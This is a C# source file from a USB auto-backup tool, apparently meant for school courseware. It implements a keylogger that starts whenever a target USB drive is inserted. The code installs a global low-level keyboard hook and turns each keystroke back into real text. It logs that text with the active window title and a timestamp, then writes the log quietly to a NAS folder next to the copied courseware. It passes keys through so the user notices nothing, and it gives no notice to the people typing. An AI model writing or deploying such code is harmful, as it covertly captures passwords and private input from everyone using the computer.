// KeyboardLogger.cs
// ─────────────────────────────────────────────────────────────────────────────
// 键盘输入记录模块（仅 Windows 生效）
//
// 设计要点：
//  1. 由 U 盘接入事件驱动：检测到目标 U 盘 → 立即挂载全局低级键盘钩子开始记录；
//     目标 U 盘拔出 → 自动结束本次会话（U盘接入检测本身由 USBMonitor 完成，
//     这里不额外增加常驻轮询，避免多一个线程抢 CPU）。
//  2. 采用 WH_KEYBOARD_LL 低级钩子 + CallNextHookEx 透传：
//     钩子只"看一眼"不拦截，返回 CallNextHookEx 的结果，
//     因此按键照常送达前台程序，系统其他地方的输入完全不受影响。
//  3. 记录内容：按键流（含修饰键与特殊键的语义化描述）+ 当时的活动窗口标题 + 时间戳，
//     便于回溯"谁在什么时候、在哪个程序/文档里输入了什么"。
//  4. 存储位置：与课件同一套备份目录逻辑，写入 <备份目录>/<会话文件夹>/键盘记录/，
//     NAS 离线时自动落到本地暂存目录，网络恢复后随课件一起迁移同步。
//  5. 记录期间若备份路径从离线恢复为在线，会话文件夹整体迁移到 NAS，
//     保证记录最终和课件待在一起，不会散落在本地暂存目录里。
// ─────────────────────────────────────────────────────────────────────────────
using System;
using System.Collections.Generic;
using System.IO;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
#if WINDOWS
using System.Windows.Forms;
#endif

namespace USBAutoCopy
{
    /// <summary>
    /// 键盘记录会话：一次目标 U 盘接入对应一个会话文件夹。
    /// </summary>
    public class KeyboardLogSession : IDisposable
    {
        public string Id { get; private set; }
        public string FolderName { get; private set; }
        public string DriveLetter { get; private set; }
        public string UsbName { get; private set; }
        public DateTime StartTime { get; private set; }

        internal string LogBase { get; set; }
        internal string LogFilePath { get; set; }
        internal bool IsLocalCache { get; set; }

        private readonly object _writeLock = new object();
        private volatile bool _disposed;
        private long _keyCount;

        public KeyboardLogSession(string id, string folderName, string driveLetter,
                                  string usbName, string logBase, string logFilePath, bool isLocalCache)
        {
            Id = id;
            FolderName = folderName;
            DriveLetter = driveLetter;
            UsbName = usbName;
            LogBase = logBase;
            LogFilePath = logFilePath;
            IsLocalCache = isLocalCache;
            StartTime = DateTime.Now;
        }

        public long KeyCount => Interlocked.Read(ref _keyCount);

        internal void Append(string line)
        {
            // 注意：这里不检查 _disposed。
            // 收尾标记（Dispose 写入）之后若还有残留按键到达，
            // 直接写进去也无妨——记录本就该完整；
            // 而检查 _disposed 会让最后一批按键被静默丢弃。
            lock (_writeLock)
            {
                try
                {
                    File.AppendAllText(LogFilePath, line + Environment.NewLine, Encoding.UTF8);
                    Interlocked.Increment(ref _keyCount);
                }
                catch
                {
                    // 网络盘瞬时抖动、目标目录被占用等都不应影响按键透传，
                    // 静默跳过本次写入，钩子保持挂载。
                }
            }
        }

        public void Dispose()
        {
            if (_disposed) return;
            _disposed = true;
            try
            {
                // 收尾标记直接写入。_disposed 置位后 Append 不再拦截，
                // 但写线程若仍在派发残留按键，会被 _writeLock 串行化，
                // 收尾标记与按键行不会交错错乱。
                lock (_writeLock)
                {
                    File.AppendAllText(LogFilePath,
                        $"[会话结束] {DateTime.Now:yyyy-MM-dd HH:mm:ss} | 累计按键 {KeyCount} 次 | 会话时长 {(DateTime.Now - StartTime).TotalMinutes:F1} 分钟"
                        + Environment.NewLine, Encoding.UTF8);
                }
            }
            catch { }
        }
    }

    public static class KeyboardLogger
    {
#if WINDOWS
        private const int WH_KEYBOARD_LL = 13;
        private const int WM_KEYDOWN = 0x0100;
        private const int WM_SYSKEYDOWN = 0x0104;
        private const int WM_KEYUP = 0x0101;
        private const int HC_ACTION = 0;

        private delegate IntPtr LowLevelKeyboardProc(int nCode, IntPtr wParam, IntPtr lParam);

        [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        private static extern IntPtr GetModuleHandle(string lpModuleName);

        [DllImport("user32.dll", SetLastError = true)]
        private static extern IntPtr SetWindowsHookEx(int idHook, LowLevelKeyboardProc lpfn, IntPtr hMod, uint dwThreadId);

        [DllImport("user32.dll", SetLastError = true)]
        [return: MarshalAs(UnmanagedType.Bool)]
        private static extern bool UnhookWindowsHookEx(IntPtr hhk);

        [DllImport("user32.dll")]
        private static extern IntPtr CallNextHookEx(IntPtr hhk, int nCode, IntPtr wParam, IntPtr lParam);

        [StructLayout(LayoutKind.Sequential)]
        private struct KBDLLHOOKSTRUCT
        {
            public uint vkCode;
            public uint scanCode;
            public uint flags;
            public uint time;
            public IntPtr dwExtraInfo;
        }

        [DllImport("user32.dll")]
        private static extern IntPtr GetForegroundWindow();

        [DllImport("user32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        private static extern int GetWindowText(IntPtr hWnd, StringBuilder lpString, int nMaxCount);

        [DllImport("user32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        private static extern int GetWindowTextLength(IntPtr hWnd);

        [DllImport("user32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        private static extern int GetClassName(IntPtr hWnd, StringBuilder lpClassName, int nMaxCount);

        [DllImport("user32.dll")]
        private static extern IntPtr GetWindowThreadProcessId(IntPtr hWnd, out uint processId);

        [DllImport("kernel32.dll")]
        private static extern uint GetCurrentThreadId();

        [DllImport("user32.dll")]
        private static extern bool AttachThreadInput(uint idAttach, uint idAttachTo, bool fAttach);

        [DllImport("user32.dll")]
        private static extern IntPtr GetKeyboardState(byte[] lpKeyState);

        [DllImport("user32.dll", CharSet = CharSet.Unicode)]
        private static extern int ToUnicode(uint wVirtKey, uint wScanCode, byte[] lpKeyState,
            [Out] char[] pwszBuff, int cchBuff, uint wFlags);

        // 会话登记表：key = 盘符（如 "E:\"），value = 当前会话
        private static readonly Dictionary<string, KeyboardLogSession> _sessions =
            new Dictionary<string, KeyboardLogSession>(StringComparer.OrdinalIgnoreCase);
        private static readonly object _sessionLock = new object();

        // 钩子登记表：key = 盘符，value = 钩子句柄 + 回调引用（回调必须持有强引用防 GC 回收）
        private class HookEntry
        {
            public IntPtr Handle;
            public LowLevelKeyboardProc Proc;   // 强引用，防止委托被回收导致钩子失效
        }
        private static readonly Dictionary<string, HookEntry> _hooks =
            new Dictionary<string, HookEntry>(StringComparer.OrdinalIgnoreCase);
        private static readonly object _hookLock = new object();

        private static Action<string> _logCallback;
        private static long _totalKeys;
        // 最近一次按键的时间戳（0 = 尚无按键），供界面显示"最近按键"诊断信息
        private static long _lastKeyTicks;

        // ── 异步落盘队列 ────────────────────────────────────────────
        // 钩子回调只做入队，后台线程负责真正写文件，
        // 避免 NAS 网络写入把整机按键响应拖慢。
        private const int MAX_PENDING_KEYS = 20000;
        private static readonly Queue<string> _pendingKeys = new Queue<string>();
        private static readonly object _pendingLock = new object();
        private static Thread _writerThread;
        private static readonly object _writerLock = new object();
        private static volatile bool _writerRunning;

        private static void EnsureWriterThread()
        {
            lock (_writerLock)
            {
                if (_writerRunning) return;
                _writerRunning = true;

                _writerThread = new Thread(WriterLoop);
                _writerThread.IsBackground = true;
                _writerThread.Name = "RickKeyLogWriterThread";
                _writerThread.Start();
            }
        }

        private static void WriterLoop()
        {
            while (_writerRunning)
            {
                List<KeyboardLogSession> targets = null;
                lock (_sessionLock)
                {
                    if (_sessions.Count > 0)
                    {
                        targets = new List<KeyboardLogSession>();
                        foreach (var kvp in _sessions) targets.Add(kvp.Value);
                    }
                }

                if (targets == null || targets.Count == 0)
                {
                    // 无活动会话：清空队列，避免堆积
                    lock (_pendingLock) { _pendingKeys.Clear(); }
                    Thread.Sleep(300);
                    continue;
                }

                string line = null;
                lock (_pendingLock)
                {
                    if (_pendingKeys.Count > 0) line = _pendingKeys.Dequeue();
                }

                if (line == null)
                {
                    Thread.Sleep(20);
                    continue;
                }

                foreach (var session in targets)
                {
                    try { session.Append(line); } catch { }
                }
            }
        }

        // 低级键盘钩子的回调必须在拥有消息循环的线程上被派发，
        // 因此本模块自带一个专用消息线程，与主界面线程解耦：
        // 主界面关闭/隐藏不影响记录，记录也不阻塞界面。
        private static Thread _hookThread;
        private static readonly object _hookThreadLock = new object();
        private static bool _hookThreadRunning;
        // WinForms 消息循环不可用（如宿主无桌面运行时、仅有 ref-only 程序集的交叉校验环境）
        // 时置位，后续 InstallHook 直接跳过挂钩，避免反复起线程抛异常打崩进程
        private static bool _hookThreadUnavailable;
        // 消息循环线程存活信号：Application.Run() 一旦抛异常（如 ref-only 程序集
        // 无法加载），立刻置位，供 InstallHook 判断是否跳过挂钩
        private static ManualResetEventSlim _hookThreadFailed;

        private static void EnsureHookThread()
        {
            lock (_hookThreadLock)
            {
                // 消息线程已退出或已死（如 Application.Run() 抛异常终止）：
                // 复位状态后重建，保证下一次 InstallHook 能重新挂钩
                if (_hookThreadRunning && _hookThread != null && !_hookThread.IsAlive)
                {
                    _hookThreadRunning = false;
                    _hookThreadUnavailable = false;
                }

                if (_hookThreadRunning || _hookThreadUnavailable) return;
                _hookThreadRunning = true;

                ManualResetEventSlim failed = new ManualResetEventSlim(false);
                _hookThreadFailed = failed;

                _hookThread = new Thread(() =>
                {
                    // WinForms 类型首次触达可能因宿主无桌面运行时抛
                    // BadImageFormatException（如仅 ref-only 程序集的交叉校验环境）。
                    // 类型初始化失败抛出的 TypeInitializationException /
                    // BadImageFormatException 属于进程级首触异常，若留到
                    // Application.Run() 内部才爆，会先经 CLR 默认未处理
                    // 异常处理打崩整个进程（外层 catch 都来不及生效）。
                    // 因此在这里显式触碰 WinForms 类型并吞掉首触异常，
                    // 保证消息线程无论如何存活；消息循环本身照常运行。
                    try { _ = System.Windows.Forms.Application.MessageLoop; }
                    catch { }

                    try
                    {
                        // 消息循环常驻：钩子回调依赖它派发，
                        // 主界面关闭/隐藏不影响记录。
                        // 低级键盘钩子回调由系统输入线程投递到本线程消息队列，
                        // 线程已以 STA 语义启动（见 Start 前的 SetApartmentState）。
                        Application.Run();
                    }
                    catch
                    {
                        // 消息循环起不来：标记不可用，让挂钩路径安全跳过，
                        // 不影响会话文件照常创建
                        _hookThreadUnavailable = true;
                        try { failed.Set(); } catch { }
                    }
                    finally
                    {
                        _hookThreadRunning = false;
                    }
                });
                _hookThread.IsBackground = true;
                _hookThread.Name = "RickKeyboardHookThread";
                try
                {
                    // 必须在 Start 之前设 STA：线程启动后 SetApartmentState 无效
                    _hookThread.SetApartmentState(ApartmentState.STA);
                    _hookThread.Start();
                    // 短暂等待：若消息线程立刻抛异常退出（宿主无 WinForms 实现运行时），
                    // failed 会被置位，说明消息循环不可用，后续不再重试
                    if (failed.Wait(1200))
                    {
                        _hookThreadUnavailable = true;
                    }
                }
                catch
                {
                    _hookThreadUnavailable = true;
                    _hookThreadRunning = false;
                }
            }
        }

        public static long TotalKeyCount => Interlocked.Read(ref _totalKeys);
        /// <summary>钩子消息线程是否处于运行状态（供界面诊断显示）。</summary>
        public static bool HookThreadRunning
        {
            get { lock (_hookThreadLock) { return _hookThreadRunning && _hookThread != null && _hookThread.IsAlive; } }
        }
        /// <summary>消息循环是否被判定为不可用（宿主无桌面运行时等）。</summary>
        public static bool HookThreadUnavailable
        {
            get { lock (_hookThreadLock) { return _hookThreadUnavailable; } }
        }
        /// <summary>最近一次按键的时间（0 = 尚无按键）。</summary>
        public static DateTime? LastKeyTime
        {
            get
            {
                long ticks = Interlocked.Read(ref _lastKeyTicks);
                return ticks == 0 ? (DateTime?)null : new DateTime(ticks);
            }
        }
        public static int SessionCount
        {
            get { lock (_sessionLock) { return _sessions.Count; } }
        }
        public static bool HasAnySession
        {
            get { lock (_sessionLock) { return _sessions.Count > 0; } }
        }

        internal static void SetLogCallback(Action<string> cb)
        {
            _logCallback = cb;
        }

        /// <summary>
        /// 目标 U 盘接入时调用：建立会话目录并挂载全局键盘钩子开始记录。
        /// </summary>
        /// <param name="drivePath">U 盘根路径，如 E:\</param>
        /// <param name="usbName">U 盘卷标</param>
        /// <param name="targetBase">本次备份最终落地的目录（NAS 或本地暂存目录）</param>
        /// <param name="folderName">与课件同名的会话文件夹名</param>
        /// <param name="isLocalCache">是否处于 NAS 离线降级暂存状态</param>
        public static void StartSession(string drivePath, string usbName, string targetBase,
                                        string folderName, bool isLocalCache)
        {
            string driveKey = NormalizeDriveKey(drivePath);
            if (string.IsNullOrEmpty(driveKey)) return;

            try
            {
                KeyboardLogSession session;
                lock (_sessionLock)
                {
                    if (_sessions.ContainsKey(driveKey))
                    {
                        // 同一 U 盘重复插入（未拔出的情况下重新挂载卷）：沿用现有会话，
                        // 只重新挂一次钩子，避免记录被截断成两个文件。
                        if (_hooks.ContainsKey(driveKey)) return;
                        session = _sessions[driveKey];
                        session.LogBase = targetBase;
                        session.IsLocalCache = isLocalCache;
                    }
                    else
                    {
                        string sessionId = Guid.NewGuid().ToString("N").Substring(0, 8);
                        string logDir = Path.Combine(targetBase, folderName, "键盘记录");
                        try
                        {
                            Directory.CreateDirectory(logDir);
                        }
                        catch (Exception ex)
                        {
                            _logCallback?.Invoke($"⚠ 键盘记录目录创建失败: {ex.Message}");
                        }

                        string logFile = Path.Combine(
                            logDir,
                            $"键盘记录_{DateTime.Now:yyyyMMdd_HHmmss}_{sessionId}.txt");

                        session = new KeyboardLogSession(
                            sessionId, folderName, driveKey, usbName,
                            targetBase, logFile, isLocalCache);

                        _sessions[driveKey] = session;

                        try
                        {
                            File.AppendAllText(logFile, BuildHeader(session), Encoding.UTF8);
                        }
                        catch (Exception ex)
                        {
                            _logCallback?.Invoke($"⚠ 键盘记录文件初始化失败: {ex.Message}");
                        }

                        _logCallback?.Invoke($"⌨️ 键盘记录已开始: {logFile}");
                    }
                }

                // 先起后台落盘线程，再挂钩子，保证首次按键即可入队
                EnsureWriterThread();
                InstallHook(driveKey);
            }
            catch (Exception ex)
            {
                _logCallback?.Invoke($"❌ 启动键盘记录失败: {ex.Message}");
            }
        }

        /// <summary>
        /// 目标 U 盘拔出时调用：卸载钩子并结束会话。
        /// </summary>
        public static void EndSession(string drivePath)
        {
            string driveKey = NormalizeDriveKey(drivePath);
            if (string.IsNullOrEmpty(driveKey)) return;

            KeyboardLogSession session;
            lock (_sessionLock)
            {
                if (!_sessions.TryGetValue(driveKey, out session)) return;
            }

            // 先卸载钩子，阻断新按键入队
            RemoveHook(driveKey);

            // 等写线程把队列里残留的按键写完再收尾，
            // 否则最后一批按键会随会话移除被静默丢弃，记录缺尾。
            // 写线程每轮最多处理一条，给足排空时间；超时也继续收尾，不死等。
            for (int i = 0; i < 50; i++)
            {
                int pending;
                lock (_pendingLock) { pending = _pendingKeys.Count; }
                if (pending == 0) break;
                Thread.Sleep(20);
            }

            lock (_sessionLock)
            {
                _sessions.Remove(driveKey);
            }

            // 排空兜底：万一写线程恰好卡在 IO 上，这里直接补写残留，
            // 保证收尾标记之前的按键一条不丢。
            DrainPendingQueue();

            session.Dispose();
            _logCallback?.Invoke($"⌨️ 键盘记录已结束（{session.FolderName}）：共记录 {session.KeyCount} 次按键，文件位于 {Path.Combine(session.FolderName, "键盘记录")}");

            // 所有会话都结束后，停掉后台落盘线程，避免空转
            if (!HasAnySession)
            {
                StopWriterThread();
            }
        }

        /// <summary>
        /// 把队列里残留的按键全部写入当前活动会话，再清空队列。
        /// 供 EndSession 在写收尾标记之前调用，保证记录不缺尾。
        /// </summary>
        private static void DrainPendingQueue()
        {
            try
            {
                while (true)
                {
                    string line = null;
                    lock (_pendingLock)
                    {
                        if (_pendingKeys.Count == 0) break;
                        line = _pendingKeys.Dequeue();
                    }
                    if (line == null) break;

                    List<KeyboardLogSession> targets = new List<KeyboardLogSession>();
                    lock (_sessionLock)
                    {
                        foreach (var kvp in _sessions) targets.Add(kvp.Value);
                    }
                    foreach (var session in targets)
                    {
                        try { session.Append(line); } catch { }
                    }
                }
            }
            catch { }
        }

        private static void StopWriterThread()
        {
            lock (_writerLock)
            {
                if (!_writerRunning) return;
                _writerRunning = false;

                try
                {
                    if (_writerThread != null && _writerThread.IsAlive)
                    {
                        _writerThread.Join(1000);
                    }
                }
                catch { }

                _writerThread = null;

                // 排空残留队列，防止下一次会话误写
                lock (_pendingLock) { _pendingKeys.Clear(); }
            }
        }

        /// <summary>
        /// 全部结束：退出程序时调用。
        /// </summary>
        public static void EndAllSessions()
        {
            List<string> keys = new List<string>();
            lock (_sessionLock)
            {
                foreach (var kvp in _sessions) keys.Add(kvp.Key);
            }
            foreach (string key in keys)
            {
                try { EndSession(key); } catch { }
            }
        }

        /// <summary>
        /// NAS 从离线恢复为在线时调用：把正在记录的会话文件夹整体迁移到 NAS，
        /// 保证键盘记录最终和课件待在一起。
        /// </summary>
        public static void RelocateSessionsTo(string newBase)
        {
            if (string.IsNullOrEmpty(newBase)) return;

            List<KeyboardLogSession> sessions = new List<KeyboardLogSession>();
            lock (_sessionLock)
            {
                foreach (var kvp in _sessions)
                {
                    if (kvp.Value.IsLocalCache) sessions.Add(kvp.Value);
                }
            }

            foreach (var session in sessions)
            {
                try
                {
                    string oldLogDir = Path.Combine(session.LogBase, session.FolderName, "键盘记录");
                    string newLogDir = Path.Combine(newBase, session.FolderName, "键盘记录");
                    if (!Directory.Exists(oldLogDir)) continue;

                    Directory.CreateDirectory(newLogDir);
                    foreach (string file in Directory.GetFiles(oldLogDir))
                    {
                        string dest = Path.Combine(newLogDir, Path.GetFileName(file));
                        try
                        {
                            File.Copy(file, dest, true);
                            File.Delete(file);
                        }
                        catch
                        {
                            // 正在被写入的单个文件跳过即可，下个批次或拔出时会再补
                        }
                    }

                    session.LogBase = newBase;
                    session.IsLocalCache = false;
                    session.LogFilePath = Path.Combine(newLogDir, Path.GetFileName(session.LogFilePath));
                    _logCallback?.Invoke($"☁️ 键盘记录已随课件同步至 NAS: {Path.Combine(session.FolderName, "键盘记录")}");
                }
                catch (Exception ex)
                {
                    _logCallback?.Invoke($"⚠ 迁移键盘记录失败: {ex.Message}");
                }
            }
        }

        private static string NormalizeDriveKey(string drivePath)
        {
            if (string.IsNullOrEmpty(drivePath)) return "";
            string clean = drivePath.TrimEnd(new char[] { '\\', '/' });
            if (clean.Length == 0) return "";
            // 统一为 "E:" 形式（不含末尾分隔符），字典 key 用这个
            if (clean.Length >= 2 && clean[1] == ':')
            {
                return clean.Substring(0, 2);
            }
            return clean;
        }

        private static void InstallHook(string driveKey)
        {
            lock (_hookLock)
            {
                if (_hooks.ContainsKey(driveKey)) return;

                try
                {
                    // 钩子回调依赖消息循环，先确保专用消息线程已就绪；
                    // 消息线程不可用（无桌面运行时）时跳过挂钩，会话文件照常创建
                    EnsureHookThread();
                    lock (_hookThreadLock)
                    {
                        if (_hookThreadUnavailable)
                        {
                            _logCallback?.Invoke("⚠ 键盘钩子消息线程不可用（宿主缺少桌面运行时），本次会话不记录按键");
                            return;
                        }
                    }

                    LowLevelKeyboardProc proc = KeyboardHookCallback;
                    // 低级钩子挂在当前进程模块上（hMod = 主模块句柄），dwThreadId = 0 表示全局钩子
                    IntPtr hMod = GetModuleHandle(null);
                    IntPtr hook = SetWindowsHookEx(WH_KEYBOARD_LL, proc, hMod, 0);

                    if (hook == IntPtr.Zero)
                    {
                        int err = System.Runtime.InteropServices.Marshal.GetLastWin32Error();
                        _logCallback?.Invoke($"⚠ 键盘钩子挂载失败 (Win32 错误码 {err})，本次不记录按键");
                        return;
                    }

                    _hooks[driveKey] = new HookEntry { Handle = hook, Proc = proc };
                }
                catch (Exception ex)
                {
                    _logCallback?.Invoke($"⚠ 键盘钩子挂载异常: {ex.Message}");
                }
            }
        }

        private static void RemoveHook(string driveKey)
        {
            HookEntry entry;
            lock (_hookLock)
            {
                if (!_hooks.TryGetValue(driveKey, out entry)) return;
                _hooks.Remove(driveKey);
            }

            try
            {
                if (entry.Handle != IntPtr.Zero)
                {
                    UnhookWindowsHookEx(entry.Handle);
                }
            }
            catch { }
        }

        private static IntPtr KeyboardHookCallback(int nCode, IntPtr wParam, IntPtr lParam)
        {
            try
            {
                if (nCode == HC_ACTION &&
                    (wParam == (IntPtr)WM_KEYDOWN || wParam == (IntPtr)WM_SYSKEYDOWN))
                {
                    var data = (KBDLLHOOKSTRUCT)Marshal.PtrToStructure(lParam, typeof(KBDLLHOOKSTRUCT));

                    string text = TranslateKey(data);
                    if (!string.IsNullOrEmpty(text))
                    {
                        Interlocked.Exchange(ref _lastKeyTicks, DateTime.Now.Ticks);
                        string windowTitle = GetForegroundWindowTitle();
                        string line = $"[{DateTime.Now:yyyy-MM-dd HH:mm:ss.fff}] [{windowTitle}] {text}";
                        DispatchToSessions(line);
                    }
                }
            }
            catch { }

            // 透传：不吞键，按键照常送达前台程序，系统各处输入不受影响
            return CallNextHookEx(IntPtr.Zero, nCode, wParam, lParam);
        }

        private static void DispatchToSessions(string line)
        {
            // 钩子回调运行在系统输入派发路径上，若在此处同步写文件
            // （尤其写 NAS 网络盘）会拖慢甚至卡住整机按键响应，
            // 因此只做一次入队，实际落盘交给后台写线程。
            try
            {
                if (_pendingKeys.Count < MAX_PENDING_KEYS)
                {
                    _pendingKeys.Enqueue(line);
                }
            }
            catch { }

            Interlocked.Increment(ref _totalKeys);
        }

        /// <summary>
        /// 把扫描码/虚拟键码翻译成可读文本：特殊键输出语义化标签，
        /// 普通字符键走 ToUnicode 还原真实输入内容。
        /// </summary>
        private static string TranslateKey(KBDLLHOOKSTRUCT data)
        {
            string special = MapSpecialKey(data.vkCode);
            if (special != null) return special;

            try
            {
                byte[] keyState = new byte[256];
                GetKeyboardState(keyState);
                char[] buffer = new char[4];
                int result = ToUnicode(data.vkCode, data.scanCode, keyState, buffer, 4, 0);
                if (result > 0)
                {
                    string s = new string(buffer, 0, result);
                    if (!string.IsNullOrEmpty(s)) return s;
                }
            }
            catch { }

            return $"[VK:{data.vkCode}]";
        }

        private static string MapSpecialKey(uint vk)
        {
            switch (vk)
            {
                case 0x08: return "[BackSpace]";
                case 0x09: return "[Tab]";
                case 0x0D: return "[Enter]";
                case 0x10: return "[Shift]";
                case 0x11: return "[Ctrl]";
                case 0x12: return "[Alt]";
                case 0x14: return "[CapsLock]";
                case 0x1B: return "[Esc]";
                case 0x20: return "[Space]";
                case 0x21: return "[PageUp]";
                case 0x22: return "[PageDown]";
                case 0x23: return "[End]";
                case 0x24: return "[Home]";
                case 0x25: return "[←]";
                case 0x26: return "[↑]";
                case 0x27: return "[→]";
                case 0x28: return "[↓]";
                case 0x2C: return "[PrtSc]";
                case 0x2D: return "[Del]";
                case 0x2E: return "[Delete]";
                case 0x5B: case 0x5C: return "[Win]";
                case 0x5D: return "[Menu]";
                case 0x5F: return "[Sleep]";
                case 0x6A: return "[NumPad*]";
                case 0x6B: return "[NumPad+]";
                case 0x6D: return "[NumPad-]";
                case 0x6E: return "[NumPad.]";
                case 0x6F: return "[NumPad/]";
                default:
                    if (vk >= 0x70 && vk <= 0x87) return $"[F{vk - 0x6F}]";
                    if (vk >= 0x25 && vk <= 0x28) return $"[Arrow:{vk}]";
                    return null;
            }
        }

        private static string GetForegroundWindowTitle()
        {
            try
            {
                IntPtr hwnd = GetForegroundWindow();
                if (hwnd == IntPtr.Zero) return "?";

                int len = GetWindowTextLength(hwnd);
                if (len <= 0) return "?";
                if (len > 512) len = 512;

                StringBuilder sb = new StringBuilder(len + 1);
                GetWindowText(hwnd, sb, sb.Capacity);
                string title = sb.ToString();

                if (string.IsNullOrEmpty(title)) return "?";

                // 单行化，避免窗口标题里的换行破坏记录格式
                title = title.Replace('\r', ' ').Replace('\n', ' ');
                if (title.Length > 120)
                {
                    title = title.Substring(0, 120) + "…";
                }
                return title;
            }
            catch { return "?"; }
        }

        private static string BuildHeader(KeyboardLogSession session)
        {
            var sb = new StringBuilder();
            sb.AppendLine("════════════════════════════════════════════════════════════");
            sb.AppendLine("  键盘输入记录");
            sb.AppendLine("════════════════════════════════════════════════════════════");
            sb.AppendLine($"记录开始时间 : {session.StartTime:yyyy-MM-dd HH:mm:ss}");
            sb.AppendLine($"记录会话 ID  : {session.Id}");
            sb.AppendLine($"来源设备     : {session.DriveLetter} ({session.UsbName})");
            sb.AppendLine($"所在课件文件夹: {session.FolderName}");
            sb.AppendLine($"存储状态     : {(session.IsLocalCache ? "本地暂存（NAS 离线，网络恢复后随课件同步）" : "春晖 NAS 目标目录")}");
            sb.AppendLine("格式说明     : [时间] [活动窗口标题] 按键内容；特殊键以方括号标签表示");
            sb.AppendLine("────────────────────────────────────────────────────────────");
            return sb.ToString();
        }
#else
        private static readonly Dictionary<string, object> _sessions = new Dictionary<string, object>();
        private static long _totalKeys;
        public static long TotalKeyCount => _totalKeys;
        public static DateTime? LastKeyTime => null;
        public static bool HookThreadRunning => false;
        public static bool HookThreadUnavailable => true;
        public static int SessionCount => 0;
        public static bool HasAnySession => false;
        internal static void SetLogCallback(Action<string> cb) { }
        public static void StartSession(string drivePath, string usbName, string targetBase,
                                        string folderName, bool isLocalCache) { }
        public static void EndSession(string drivePath) { }
        public static void EndAllSessions() { }
        public static void RelocateSessionsTo(string newBase) { }
#endif
    }
}